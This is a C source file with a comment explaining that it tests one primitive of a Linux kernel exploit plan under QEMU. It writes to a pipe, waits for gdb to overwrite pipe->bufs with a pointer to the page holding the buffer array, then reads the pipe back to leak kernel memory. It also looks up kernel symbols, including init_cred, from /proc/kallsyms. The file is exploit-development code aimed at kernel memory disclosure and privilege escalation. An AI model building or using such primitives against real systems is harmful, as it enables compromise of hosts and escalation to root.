/* Validate the one novel primitive of the plan:
 *
 *   *(pipe->bufs + 0) = PG(page of bufs)   ==>   read(fd) returns that page
 *
 * where PG(V) = VMEMMAP_START | ((V - PAGE_OFFSET) >> 6).
 *
 * The pointer write is done from gdb (piperead.gdb) standing in for the
 * rb_erase primitive, because in QEMU we only want to test the *read* side.
 * If the read comes back with the page's own pipe_buffer header -- i.e.
 * ops == &anon_pipe_buf_ops at +0x10 -- then PG()/page_address() and the
 * unvalidated buf->offset/len path are all confirmed at once.
 */
#define _GNU_SOURCE
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

static unsigned long ksym(const char *name)
{
	FILE *f = fopen("/proc/kallsyms", "r");
	if (!f)
		return 0;
	char line[256], sym[160], t;
	unsigned long long a;
	unsigned long r = 0;
	while (fgets(line, sizeof line, f))
		if (sscanf(line, "%llx %c %159s", &a, &t, sym) == 3 &&
		    !strcmp(sym, name)) { r = a; break; }
	fclose(f);
	return r;
}

int main(void)
{
	setvbuf(stdout, NULL, _IONBF, 0);
	printf("[pr] anon_pipe_buf_ops=%#lx init_cred=%#lx\n",
	       ksym("anon_pipe_buf_ops"), ksym("init_cred"));
	printf("[pr] PIPE-HOLD attach gdb now (8s)\n");
	sleep(8);

	int p[2];
	if (pipe(p) != 0) { perror("pipe"); return 1; }
	static unsigned char w[4096];
	memset(w, 0x41, sizeof w);
	ssize_t n = write(p[1], w, sizeof w);
	printf("[pr] write=%zd -- gdb poke window (25s)\n", n);
	sleep(25);

	unsigned char r[1024];
	memset(r, 0xcc, sizeof r);
	n = read(p[0], r, sizeof r);
	printf("[pr] read=%zd\n", n);
	for (int i = 0; i < 96; i += 8) {
		unsigned long v;
		memcpy(&v, r + i, 8);
		printf("[pr] page+%02x = %#018lx\n", i, v);
	}
	unsigned long got_ops;
	memcpy(&got_ops, r + 0x10, 8);
	unsigned long want = ksym("anon_pipe_buf_ops");
	printf("[pr] ops_seen=%#lx ops_want=%#lx -> %s\n", got_ops, want,
	       (got_ops && got_ops == want) ? "MATCH" : "no-match");
	printf("[pr] DONE\n");
	sleep(4);
	return 0;
}
